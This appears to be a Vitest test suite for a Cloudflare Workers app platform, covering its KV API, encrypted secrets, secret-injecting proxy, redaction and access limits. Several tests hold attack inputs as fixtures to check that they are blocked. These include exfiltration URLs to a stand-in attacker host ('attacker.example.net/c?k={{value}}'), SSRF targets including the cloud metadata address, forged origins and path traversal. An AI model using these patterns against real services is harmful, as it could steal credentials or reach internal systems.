import { env } from "cloudflare:workers";
import { afterEach, beforeAll, describe, expect, it } from "vitest";
import { decryptSecret, encryptSecret, redact } from "../src/secrets";
import { pruneAudit } from "../src/audit";
import type { Env } from "../src/env";
import { appAt, awayFromMinuteEdge, call, onOutbound, OWNER, PAGE, publishHtml, TIMED, uniq } from "./helpers";

const E = env as unknown as Env;
const SECRET = "sk-live-0123456789abcdef";
const HOSTS = ["api.test"];

async function newSite(opts: Record<string, string> = {}, mount = "app") {
  const ns = uniq();
  const res = await publishHtml(OWNER, ns, mount, PAGE("app"), opts);
  const { site } = await res.json<{ site: { id: string } }>();
  const origin = await appAt(ns, mount);
  const api = (path: string, init: Parameters<typeof call>[1] = {}) =>
    call(`${origin}/_api/${path}`, { as: OWNER, mount: `/${mount}/`, ...init });
  return { ns, id: site.id, origin, api };
}

afterEach(() => onOutbound(undefined));

describe("runtime API: me and kv", () => {
  it("me returns the viewer", async () => {
    const { api } = await newSite({ allowed_emails: "viewer@example.com" });
    expect(await (await api("me", { as: "Viewer@Example.com" })).json()).toEqual({ email: "viewer@example.com", name: null, role: null, manages: false, manages_people: false });
  });

  it("kv round-trips JSON, lists by prefix, and deletes", async () => {
    const { api } = await newSite();
    expect(await (await api("kv/settings", { method: "PUT", body: JSON.stringify({ theme: "dark" }) })).json()).toEqual({ ok: true });
    await api("kv/vote%3Aalice", { method: "PUT", body: "1" });
    await api("kv/vote%3Abob", { method: "PUT", body: "2" });
    await api("kv/a%2Fb%20c", { method: "PUT", body: '"slash"' });
    expect(await (await api("kv/settings")).json()).toEqual({ value: { theme: "dark" } });
    expect(await (await api("kv/a%2Fb%20c")).json()).toEqual({ value: "slash" });
    const list = await (await api("kv?prefix=vote%3A")).json<{ key: string; value: unknown; updatedAt: number }[]>();
    expect(list.map((x) => [x.key, x.value])).toEqual([["vote:alice", 1], ["vote:bob", 2]]);
    expect(list[0]!.updatedAt).toBeGreaterThan(0);
    expect((await (await api("kv")).json<unknown[]>()).length).toBe(4);
    await api("kv/settings", { method: "DELETE" });
    const missing = await api("kv/settings");
    expect(missing.status).toBe(404);
    expect((await missing.json<{ error: { hint: string } }>()).error.hint).toBeTruthy();
  });

  it("sends a large list in pages of about 4 MB, continued with after", async () => {
    const { api } = await newSite();
    const big = JSON.stringify("x".repeat(60 * 1024));
    for (let i = 0; i < 70; i++) expect((await api(`kv/k${String(i).padStart(2, "0")}`, { method: "PUT", body: big })).status).toBe(200);
    const first = await api("kv");
    const next = first.headers.get("x-formelab-next");
    const page1 = await first.json<{ key: string }[]>();
    expect(page1.length).toBeLessThan(70);
    expect(next).toBe(encodeURIComponent(page1.at(-1)!.key));
    const second = await api(`kv?after=${next}`);
    expect(second.headers.get("x-formelab-next")).toBeNull();
    const page2 = await second.json<{ key: string }[]>();
    expect([...page1, ...page2].map((r) => r.key)).toEqual(Array.from({ length: 70 }, (_, i) => `k${String(i).padStart(2, "0")}`));
    // Small lists come whole, as before.
    expect((await api("kv?prefix=k0")).headers.get("x-formelab-next")).toBeNull();
  });

  it("enforces kv limits", async () => {
    const { api, id } = await newSite();
    expect((await api("kv/" + "k".repeat(257), { method: "PUT", body: "1" })).status).toBe(400);
    expect((await api("kv/x", { method: "PUT", body: "{not json" })).status).toBe(400);
    expect((await api("kv/x", { method: "PUT", body: JSON.stringify("x".repeat(64 * 1024)) })).status).toBe(413);
    // Fill to the 1,000 key cap directly, then try one more through the API.
    const stmts = [];
    for (let i = 0; i < 1000; i++) stmts.push(E.DB.prepare("INSERT INTO kv (site_id, key, value, updated_at) VALUES (?, ?, '1', 0)").bind(id, `k${i}`));
    await E.DB.batch(stmts);
    const over = await api("kv/one-more", { method: "PUT", body: "1" });
    expect(over.status).toBe(409);
    // Overwriting an existing key is still allowed at the cap.
    expect((await api("kv/k1", { method: "PUT", body: "2" })).status).toBe(200);
  });
});

describe("security 4: every app is its own origin", () => {
  it("an app's host only ever reaches its own data, whatever the page asks for", async () => {
    const ns = uniq();
    await publishHtml(OWNER, ns, "a", PAGE("a"));
    await publishHtml(OWNER, ns, "b", PAGE("b"), { visibility: "restricted" });
    const a = await appAt(ns, "a");
    const b = await appAt(ns, "b");
    expect(a).not.toBe(b);
    expect(new URL(a).hostname).toMatch(/^a-[a-z2-9]{4}\.example\.app$/);
    await call(`${b}/_api/kv/private`, { as: OWNER, mount: "/", method: "PUT", body: '"b-data"' });
    await call(`${b}/_api/secrets/key`, { as: OWNER, mount: "/", method: "PUT", json: { hosts: HOSTS, value: SECRET } });

    // From A's host, any mount header (B's path, another host, traversal) still means A.
    for (const forged of ["/", "/b/", `/${ns}/b/`, `${b}/`, "/../b/"]) {
      const res = await call(`${a}/_api/kv/private`, { as: OWNER, mount: forged });
      expect(res.status, forged).toBe(404);
      expect(await (await call(`${a}/_api/secrets`, { as: OWNER, mount: forged })).json()).toEqual([]);
    }
    // A sibling app's origin is a different origin: refused like any other site.
    const sneaky = await call(`${b}/_api/kv/private`, { as: OWNER, mount: "/", headers: { origin: a } });
    expect(sneaky.status).toBe(403);
    expect(await (await call(`${b}/_api/kv/private`, { as: OWNER, mount: "/" })).json()).toEqual({ value: "b-data" });
  });

  it("requires the x-formelab-mount header", async () => {
    const { origin } = await newSite();
    expect((await call(`${origin}/_api/me`, { as: OWNER })).status).toBe(400);
  });
});

describe("security 10: cross-origin requests", () => {
  it("rejects cross-origin and preflight requests to /_api/*", async () => {
    const { origin, ns } = await newSite();
    for (const bad of ["https://evil.test", `https://other.example.com`, "null", origin.replace("https:", "http:"), `https://${ns}.example.app`]) {
      const res = await call(`${origin}/_api/kv/x`, { as: OWNER, mount: "/app/", method: "PUT", body: "1", headers: { origin: bad } });
      expect(res.status, bad).toBe(403);
    }
    const pre = await call(`${origin}/_api/kv/x`, { method: "OPTIONS", headers: { origin: "https://evil.test", "access-control-request-method": "PUT" }, as: OWNER });
    expect(pre.status).toBe(403);
    expect(pre.headers.get("access-control-allow-origin")).toBeNull();
    // Same-origin requests are fine.
    const ok = await call(`${origin}/_api/kv/x`, { as: OWNER, mount: "/app/", method: "PUT", body: "1", headers: { origin } });
    expect(ok.status).toBe(200);
  });
});

describe("secrets", () => {
  it("only owners and editors can set or delete; anyone allowed can list names", async () => {
    const { api } = await newSite({ editors: "ed@example.com", allowed_emails: "viewer@example.com" });
    expect((await api("secrets/key", { method: "PUT", json: { hosts: HOSTS, value: SECRET }, as: "viewer@example.com" })).status).toBe(403);
    expect((await api("secrets/key", { method: "PUT", json: { hosts: HOSTS, value: SECRET }, as: "ed@example.com" })).status).toBe(200);
    expect(await (await api("secrets", { as: "viewer@example.com" })).json()).toEqual(["key"]);
    expect((await api("secrets/key", { method: "DELETE", as: "viewer@example.com" })).status).toBe(403);
    expect((await api("secrets/key", { method: "DELETE" })).status).toBe(200);
    expect(await (await api("secrets")).json()).toEqual([]);
  });

  it("validates names, sizes and count", async () => {
    const { api, id } = await newSite();
    for (const name of ["UPPER", "has.dot", "x".repeat(65)]) {
      expect((await api(`secrets/${name}`, { method: "PUT", json: { hosts: HOSTS, value: "v" } })).status, name).toBe(400);
    }
    expect((await api("secrets/ok", { method: "PUT", json: { hosts: HOSTS, value: 42 } })).status).toBe(400);
    expect((await api("secrets/ok", { method: "PUT", json: { hosts: HOSTS, value: "x".repeat(8 * 1024) } })).status).toBe(413);
    const stmts = [];
    for (let i = 0; i < 50; i++) stmts.push(E.DB.prepare("INSERT INTO secrets (site_id, name, iv, ciphertext, updated_at) VALUES (?, ?, 'x', 'x', 0)").bind(id, `s${i}`));
    await E.DB.batch(stmts);
    expect((await api("secrets/fifty-one", { method: "PUT", json: { hosts: HOSTS, value: "v" } })).status).toBe(409);
  });
});

describe("security 5: secret values never leak", () => {
  it("stays out of responses, the database in plaintext, the audit log, and logs", async () => {
    const logs: string[] = [];
    const orig = { log: console.log, error: console.error, warn: console.warn, info: console.info };
    for (const k of Object.keys(orig) as (keyof typeof orig)[]) console[k] = (...a: unknown[]) => logs.push(a.map(String).join(" "));
    try {
      const { api, id } = await newSite();
      const obj = { username: "svc-user", password: "pw-very-secret-123" };
      const r1 = await api("secrets/key", { method: "PUT", json: { hosts: HOSTS, value: SECRET } });
      const r2 = await api("secrets/basic", { method: "PUT", json: { hosts: HOSTS, value: obj } });
      const r3 = await api("secrets");
      // An echoing upstream (like httpbin) must not hand the key to the browser.
      let seen = "";
      onOutbound(async (req) => {
        seen = req.headers.get("authorization") ?? "";
        return Response.json({ headers: Object.fromEntries(req.headers), url: req.url });
      });
      const r4 = await api("secrets/key/proxy", { method: "POST", json: { url: "https://api.test/echo?k={{value}}", headers: { Authorization: "Bearer {{value}}" } } });
      expect(r4.status).toBe(200);
      expect(seen).toBe(`Bearer ${SECRET}`);
      const r5 = await api("secrets/basic/proxy", { method: "POST", json: { url: "https://api.test/echo", headers: { Authorization: "Basic {{basic}}", "X-Pw": "{{password}}" } } });
      // Errors don't echo the secret either.
      const r6 = await api("secrets/key/proxy", { method: "POST", json: { url: "https://127.0.0.1/?k={{value}}" } });
      expect(r6.status).toBe(400);
      const r7 = await api("secrets/key/proxy", { method: "POST", json: { url: "https://api.test/{{nope}}" } });
      expect(r7.status).toBe(400);

      const bodies = await Promise.all([r1, r2, r3, r4, r5, r6, r7].map((r) => r.text()));
      const basic = btoa("svc-user:pw-very-secret-123");
      for (const b of bodies) {
        expect(b).not.toContain(SECRET);
        expect(b).not.toContain("pw-very-secret-123");
        expect(b).not.toContain(basic);
      }
      expect(bodies[3]).toContain("[redacted]");

      const rows = await E.DB.prepare("SELECT * FROM secrets WHERE site_id = ?").bind(id).all();
      const audit = await E.DB.prepare("SELECT * FROM audit").all();
      for (const dump of [JSON.stringify(rows.results), JSON.stringify(audit.results), logs.join("\n")]) {
        expect(dump).not.toContain(SECRET);
        expect(dump).not.toContain("pw-very-secret-123");
        expect(dump).not.toContain(basic);
      }
    } finally {
      Object.assign(console, orig);
    }
  });
});

describe("security 6: ciphertext is bound to site and name", () => {
  it("decrypts only under the original site id and name", async () => {
    const { iv, ciphertext } = await encryptSecret(E, "s_one", "api_key", '"hello"');
    expect(await decryptSecret(E, "s_one", "api_key", iv, ciphertext)).toBe('"hello"');
    await expect(decryptSecret(E, "s_two", "api_key", iv, ciphertext)).rejects.toThrow();
    await expect(decryptSecret(E, "s_one", "other", iv, ciphertext)).rejects.toThrow();
  });

  it("a ciphertext copied to another site or name row is unusable", async () => {
    const a = await newSite();
    const b = await newSite();
    await a.api("secrets/key", { method: "PUT", json: { hosts: HOSTS, value: SECRET } });
    await b.api("secrets/key", { method: "PUT", json: { hosts: HOSTS, value: "b-secret-value" } });
    const rowA = (await E.DB.prepare("SELECT iv, ciphertext FROM secrets WHERE site_id = ? AND name = 'key'").bind(a.id).first<{ iv: string; ciphertext: string }>())!;
    // Swap A's ciphertext into B's row, and into a differently named row on A.
    await E.DB.prepare("UPDATE secrets SET iv = ?, ciphertext = ? WHERE site_id = ? AND name = 'key'").bind(rowA.iv, rowA.ciphertext, b.id).run();
    await E.DB.prepare("INSERT INTO secrets (site_id, name, iv, ciphertext, hosts, updated_at) VALUES (?, 'renamed', ?, ?, '[\"api.test\"]', 0)").bind(a.id, rowA.iv, rowA.ciphertext).run();
    let called = false;
    onOutbound(() => {
      called = true;
      return new Response("ok");
    });
    const r1 = await b.api("secrets/key/proxy", { method: "POST", json: { url: "https://api.test/{{value}}" } });
    const r2 = await a.api("secrets/renamed/proxy", { method: "POST", json: { url: "https://api.test/{{value}}" } });
    for (const r of [r1, r2]) {
      expect(r.status).toBe(500);
      expect((await r.json<{ error: { code: string } }>()).error.code).toBe("secret_unreadable");
    }
    expect(called).toBe(false);
  });

  it("uses a fresh IV for every write", async () => {
    const ivs = new Set<string>();
    for (let i = 0; i < 5; i++) ivs.add((await encryptSecret(E, "s", "n", "x")).iv);
    expect(ivs.size).toBe(5);
  });
});

describe("secret proxy", () => {
  let site: Awaited<ReturnType<typeof newSite>>;
  beforeAll(async () => {
    site = await newSite({ allowed_emails: "viewer@example.com" });
    await site.api("secrets/str", { method: "PUT", json: { hosts: HOSTS, value: "plainkey" } });
    await site.api("secrets/obj", { method: "PUT", json: { hosts: HOSTS, value: { public: "pk_123", secret: "sk_456", region: "eu" } } });
  });

  it("fills placeholders in url, headers and body", async () => {
    let got: { url: string; method: string; headers: Record<string, string>; body: string } | null = null;
    onOutbound(async (req) => {
      got = { url: req.url, method: req.method, headers: Object.fromEntries(req.headers), body: await req.text() };
      return new Response("created", { status: 201, headers: { "content-type": "text/plain", "set-cookie": "a=b" } });
    });
    const res = await site.api("secrets/obj/proxy", {
      method: "POST",
      json: {
        url: "https://api.test/{{region}}/items",
        method: "post",
        headers: { Authorization: "Basic {{basic}}", "X-Key": "{{ secret }}", Cookie: "steal=1" },
        body: JSON.stringify({ pk: "{{public}}" }),
      },
    });
    expect(res.status).toBe(200);
    const out = await res.json<Record<string, unknown>>();
    expect(out).toEqual({ status: 201, contentType: "text/plain", text: "created", truncated: false });
    expect(got!.url).toBe("https://api.test/eu/items");
    expect(got!.method).toBe("POST");
    expect(got!.headers.authorization).toBe("Basic " + btoa("pk_123:sk_456"));
    expect(got!.headers["x-key"]).toBe("sk_456");
    expect(got!.headers.cookie).toBeUndefined();
    expect(got!.body).toBe('{"pk":"pk_123"}');
  });

  it("rejects unknown placeholders instead of leaving them empty", async () => {
    let called = false;
    onOutbound(() => ((called = true), new Response("")));
    const res = await site.api("secrets/str/proxy", { method: "POST", json: { url: "https://api.test/?k={{key}}" } });
    expect(res.status).toBe(400);
    const { error } = await res.json<{ error: { message: string; hint: string } }>();
    expect(error.message).toContain("{{key}}");
    expect(error.hint).toContain("{{value}}");
    expect(called).toBe(false);
  });

  it("does not follow redirects", async () => {
    onOutbound(() => new Response(null, { status: 302, headers: { location: "https://169.254.169.254/" } }));
    const out = await (await site.api("secrets/str/proxy", { method: "POST", json: { url: "https://api.test/r" } })).json<{ status: number; location: string }>();
    expect(out.status).toBe(302);
    expect(out.location).toBe("https://169.254.169.254/");
  });

  it("blocks SSRF targets after substitution", async () => {
    await site.api("secrets/host", { method: "PUT", json: { hosts: HOSTS, value: "127.0.0.1" } });
    const res = await site.api("secrets/host/proxy", { method: "POST", json: { url: "https://{{value}}/admin" } });
    expect(res.status).toBe(400);
    expect((await res.json<{ error: { code: string } }>()).error.code).toBe("url_blocked");
  });

  it("validates method and body", async () => {
    onOutbound(() => new Response("x"));
    const p = (json: unknown) => site.api("secrets/str/proxy", { method: "POST", json });
    expect((await p({ url: "https://api.test/", method: "TRACE" })).status).toBe(400);
    expect((await p({ url: "https://api.test/", method: "GET", body: "x" })).status).toBe(400);
    expect((await p({ url: "https://api.test/", method: "POST", body: { obj: 1 } })).status).toBe(400);
    expect((await p({ url: "https://api.test/", method: "POST", body: "x".repeat(1024 * 1024 + 1) })).status).toBe(413);
    expect((await p({})).status).toBe(400);
    expect((await p({ url: "https://api.test/", headers: ["x"] })).status).toBe(400);
  });

  it("truncates responses over 5 MB", async () => {
    onOutbound(() => new Response("a".repeat(5 * 1024 * 1024 + 10)));
    const out = await (await site.api("secrets/str/proxy", { method: "POST", json: { url: "https://api.test/big" } })).json<{ text: string; truncated: boolean }>();
    expect(out.truncated).toBe(true);
    expect(out.text.length).toBe(5 * 1024 * 1024);
  });

  it("writes an audit row with site, secret, host, status and viewer, but not the URL", async () => {
    onOutbound(() => new Response(null, { status: 204 }));
    await site.api("secrets/str/proxy", { method: "POST", json: { url: "https://api.test/path?k={{value}}" }, as: "viewer@example.com" });
    const row = await E.DB.prepare("SELECT * FROM audit WHERE action = 'proxy' AND actor = 'viewer@example.com' ORDER BY id DESC").first<{ detail: string; target: string }>();
    expect(JSON.parse(row!.detail)).toEqual({ siteId: site.id, secret: "str", host: "api.test", status: 204 });
    expect(row!.target).toBe(`${site.ns}/app`);
    expect(row!.detail).not.toContain("path");
  });

  it("rate-limits to 60 calls per minute per site", TIMED, async () => {
    await awayFromMinuteEdge();
        const s = await newSite();
    await s.api("secrets/k", { method: "PUT", json: { hosts: HOSTS, value: "v" } });
    onOutbound(() => new Response("ok"));
    const statuses: number[] = [];
    for (let i = 0; i < 62; i++) statuses.push((await s.api("secrets/k/proxy", { method: "POST", json: { url: "https://api.test/" } })).status);
    expect(statuses.slice(0, 60).every((x) => x === 200)).toBe(true);
    expect(statuses.slice(60)).toEqual([429, 429]);
    // Another site has its own budget.
    const other = await newSite();
    await other.api("secrets/k", { method: "PUT", json: { hosts: HOSTS, value: "v" } });
    expect((await other.api("secrets/k/proxy", { method: "POST", json: { url: "https://api.test/" } })).status).toBe(200);
  });
});

describe("redaction", () => {
  it("hides a secret echoed back as is, or base64-, URL- or hex-encoded (best effort)", () => {
    const secret = "sk-live+key/0123?=";
    const bytes = new TextEncoder().encode(secret);
    const b64 = btoa(String.fromCharCode(...bytes)).replace(/=+$/, "");
    const hex = [...bytes].map((b) => b.toString(16).padStart(2, "0")).join("");
    const echoed = [secret, b64, b64.replace(/\+/g, "-").replace(/\//g, "_"), encodeURIComponent(secret), hex, hex.toUpperCase()];
    const out = redact(`{"echo": ${JSON.stringify(echoed)}}`, new Map([["value", secret]]));
    for (const form of echoed) expect(out).not.toContain(form);
    expect(out.match(/\[redacted\]/g)).toHaveLength(echoed.length);
    // Short values (under 6 characters) aren't matched, so ordinary text isn't mangled.
    expect(redact("abc and YWJj", new Map([["v", "abc"]]))).toBe("abc and YWJj");
  });
});

describe("secret proxy limits per person", () => {
  it("lets each person other than the owner make 20 calls a minute, so one can't use up the app's 60", TIMED, async () => {
    await awayFromMinuteEdge();
        const s = await newSite({ allowed_emails: "pa@example.com, pb@example.com" });
    await s.api("secrets/k", { method: "PUT", json: { hosts: HOSTS, value: "v" } });
    onOutbound(() => new Response("ok"));
    const go = (as: string) => s.api("secrets/k/proxy", { method: "POST", json: { url: "https://api.test/" }, as });
    for (let i = 0; i < 20; i++) expect((await go("pa@example.com")).status).toBe(200);
    const limited = await go("pa@example.com");
    expect(limited.status).toBe(429);
    expect((await limited.json<{ error: { message: string } }>()).error.message).toContain("You made more than 20 proxy calls");
    expect((await go("pb@example.com")).status).toBe(200);
    expect((await go(OWNER)).status).toBe(200);
  });

  it("drops app-call activity older than a year, and keeps changes people made", async () => {
    const old = Date.now() - 400 * 86_400_000;
    const tag = uniq();
    await E.DB.batch([
      E.DB.prepare("INSERT INTO audit (at, actor, action, target) VALUES (?, ?, 'proxy', ?)").bind(old, OWNER, tag),
      E.DB.prepare("INSERT INTO audit (at, actor, action, target) VALUES (?, ?, 'gemini', ?)").bind(old, OWNER, tag),
      E.DB.prepare("INSERT INTO audit (at, actor, action, target) VALUES (?, ?, 'update_site', ?)").bind(old, OWNER, tag),
      E.DB.prepare("INSERT INTO audit (at, actor, action, target) VALUES (?, ?, 'proxy', ?)").bind(Date.now(), OWNER, tag),
    ]);
    await pruneAudit(E);
    const { results } = await E.DB.prepare("SELECT action, at FROM audit WHERE target = ? ORDER BY id").bind(tag).all<{ action: string; at: number }>();
    expect(results.map((r) => r.action)).toEqual(["update_site", "proxy"]);
    expect(results[1]!.at).toBeGreaterThan(old);
  });
});

describe("secret host allow-lists", () => {
  it("refuses to send a secret to a host it wasn't saved for (exfiltration by a viewer)", async () => {
    const s = await newSite({ visibility: "all" });
    await s.api("secrets/key", { method: "PUT", json: { hosts: ["api.test"], value: SECRET } });
    let called = false;
    onOutbound(() => ((called = true), new Response("ok")));
    for (const url of [
      "https://attacker.example.net/c?k={{value}}",
      "https://api.test.attacker.example.net/?k={{value}}",
      "https://{{value}}.attacker.example.net/",
    ]) {
      const res = await s.api("secrets/key/proxy", { as: "mallory@example.com", method: "POST", json: { url } });
      expect(res.status, url).toBe(403);
      const body = await res.text();
      expect(JSON.parse(body).error.code).toBe("host_not_allowed");
      expect(body).not.toContain(SECRET);
    }
    expect(called).toBe(false);
  });

  it("allows listed hosts and subdomains of a wildcard, but not the wildcard's own domain", async () => {
    const s = await newSite();
    await s.api("secrets/key", { method: "PUT", json: { hosts: ["API.Test.", "*.example.org"], value: SECRET } });
    const hit: string[] = [];
    onOutbound((req) => (hit.push(new URL(req.url).hostname), new Response("ok")));
    const p = (url: string) => s.api("secrets/key/proxy", { method: "POST", json: { url } });
    expect((await p("https://api.test/x")).status).toBe(200);
    expect((await p("https://eu.example.org/x")).status).toBe(200);
    expect((await p("https://a.b.example.org/x")).status).toBe(200);
    expect((await p("https://example.org/x")).status).toBe(403);
    expect((await p("https://badexample.org/x")).status).toBe(403);
    expect(hit).toEqual(["api.test", "eu.example.org", "a.b.example.org"]);
  });

  it("requires a valid, public hosts list when setting a secret", async () => {
    const s = await newSite();
    const put = (hosts: unknown) => s.api("secrets/key", { method: "PUT", json: { value: SECRET, hosts } });
    for (const bad of [undefined, [], "api.test", ["https://api.test"], ["api.test/path"], ["localhost"], ["127.0.0.1"], ["10.0.0.1"], ["example.com"], ["x.example.com"], ["example.app"], ["x.example.app"], ["*.example.app"], ["*"], ["*.com"], ["single"], [42], Array(21).fill("api.test")]) {
      expect((await put(bad)).status, JSON.stringify(bad)).toBe(400);
    }
    expect((await put(["api.test"])).status).toBe(200);
  });

  it("refuses secrets saved before host lists until they are set again", async () => {
    const s = await newSite();
    const { iv, ciphertext } = await encryptSecret(E, s.id, "old", JSON.stringify(SECRET));
    await E.DB.prepare("INSERT INTO secrets (site_id, name, iv, ciphertext, updated_at) VALUES (?, 'old', ?, ?, 0)").bind(s.id, iv, ciphertext).run();
    let called = false;
    onOutbound(() => ((called = true), new Response("ok")));
    const res = await s.api("secrets/old/proxy", { method: "POST", json: { url: "https://api.test/?k={{value}}" } });
    expect(res.status).toBe(409);
    expect((await res.json<{ error: { code: string } }>()).error.code).toBe("secret_needs_hosts");
    expect(called).toBe(false);
    await s.api("secrets/old", { method: "PUT", json: { hosts: ["api.test"], value: SECRET } });
    expect((await s.api("secrets/old/proxy", { method: "POST", json: { url: "https://api.test/?k={{value}}" } })).status).toBe(200);
  });

  it("records the hosts in the audit log", async () => {
    const s = await newSite();
    await s.api("secrets/key", { method: "PUT", json: { hosts: ["api.test"], value: SECRET } });
    const row = await E.DB.prepare("SELECT detail FROM audit WHERE action = 'secret_set' AND target = ? ORDER BY id DESC").bind(`${s.ns}/app`).first<{ detail: string }>();
    expect(JSON.parse(row!.detail).hosts).toEqual(["api.test"]);
  });
});

describe("who can change an app's data", () => {
  const V = "kv-viewer@example.com";
  const ED = "kv-editor@example.com";
  const code = async (r: Response) => (await r.json<{ error: { code: string } }>()).error.code;

  it("new apps let only the owner and editors change shared data; viewers can read it", async () => {
    const s = await newSite({ allowed_emails: V, editors: ED });
    expect((await s.api("kv/config", { method: "PUT", body: '{"title":"Hi"}' })).status).toBe(200);
    expect(await (await s.api("kv/config", { as: V })).json()).toEqual({ value: { title: "Hi" } });
    expect((await s.api("kv", { as: V })).status).toBe(200);

    const put = await s.api("kv/config", { as: V, method: "PUT", body: "null" });
    expect(put.status).toBe(403);
    expect(await code(put)).toBe("read_only_data");
    expect((await s.api("kv/config", { as: V, method: "DELETE" })).status).toBe(403);
    expect(await (await s.api("kv/config")).json()).toEqual({ value: { title: "Hi" } });
    expect((await s.api("kv/config", { as: ED, method: "PUT", body: '"by editor"' })).status).toBe(200);
  });

  it("the owner can let everyone change it, and apps from before keep that", async () => {
    const s = await newSite({ allowed_emails: V });
    const patch = (json: unknown, as = OWNER) => call(`/_api/admin/sites/${s.id}`, { as, method: "PATCH", json });
    expect((await patch({ data_writes: "sometimes" })).status).toBe(400);
    const r = await patch({ data_writes: "everyone" });
    expect((await r.json<{ dataWrites: string }>()).dataWrites).toBe("everyone");
    expect((await s.api("kv/votes", { as: V, method: "PUT", body: "1" })).status).toBe(200);
    expect((await patch({ data_writes: "editors" })).status).toBe(200);
    expect((await s.api("kv/votes", { as: V, method: "PUT", body: "2" })).status).toBe(403);
    // Apps that existed before the setting get "all" from the migration's column default.
    await E.DB.prepare("UPDATE sites SET kv_writes = 'all' WHERE id = ?").bind(s.id).run();
    expect((await s.api("kv/votes", { as: V, method: "PUT", body: "3" })).status).toBe(200);
  });

  it("publish can set it for a new app", async () => {
    const s = await newSite({ allowed_emails: V, data_writes: "everyone" });
    expect((await s.api("kv/x", { as: V, method: "PUT", body: "1" })).status).toBe(200);
  });

  it("kv.mine is private to each person, whatever the setting", async () => {
    const W = "kv-other@example.com";
    const s = await newSite({ allowed_emails: `${V}, ${W}` });
    expect((await s.api("me/kv/prefs", { as: V, method: "PUT", body: '{"theme":"dark"}' })).status).toBe(200);
    expect(await (await s.api("me/kv/prefs", { as: V })).json()).toEqual({ value: { theme: "dark" } });
    // Nobody else sees it: not another viewer, not the owner, not through shared KV.
    expect((await s.api("me/kv/prefs", { as: W })).status).toBe(404);
    expect((await s.api("me/kv/prefs")).status).toBe(404);
    expect(await (await s.api("me/kv", { as: W })).json()).toEqual([]);
    expect((await s.api("kv/prefs")).status).toBe(404);
    expect(await (await s.api("kv")).json()).toEqual([]);
    // Each person has their own copy of a key, and can delete only their own.
    await s.api("me/kv/prefs", { as: W, method: "PUT", body: '"w"' });
    await s.api("me/kv/prefs", { as: W, method: "DELETE" });
    expect(await (await s.api("me/kv/prefs", { as: V })).json()).toEqual({ value: { theme: "dark" } });
  });

  it("caps each person's private keys without touching the shared limit", async () => {
    const s = await newSite({ allowed_emails: V });
    const stmts = [];
    for (let i = 0; i < 200; i++) stmts.push(E.DB.prepare("INSERT INTO kv_user (site_id, email, key, value, updated_at) VALUES (?, ?, ?, '1', 0)").bind(s.id, V, `k${i}`));
    await E.DB.batch(stmts);
    const over = await s.api("me/kv/one-more", { as: V, method: "PUT", body: "1" });
    expect(over.status).toBe(409);
    expect(await code(over)).toBe("too_many_keys");
    expect((await s.api("me/kv/k1", { as: V, method: "PUT", body: "2" })).status).toBe(200);
    expect((await s.api("kv/shared", { method: "PUT", body: "1" })).status).toBe(200);
  });

  it("deleting the app deletes everyone's private data", async () => {
    const s = await newSite({ allowed_emails: V });
    await s.api("me/kv/prefs", { as: V, method: "PUT", body: "1" });
    expect((await call(`/_api/admin/sites/${s.id}`, { as: OWNER, method: "DELETE" })).status).toBe(200);
    const n = await E.DB.prepare("SELECT COUNT(*) AS n FROM kv_user WHERE site_id = ?").bind(s.id).first<{ n: number }>();
    expect(n!.n).toBe(0);
  });
});
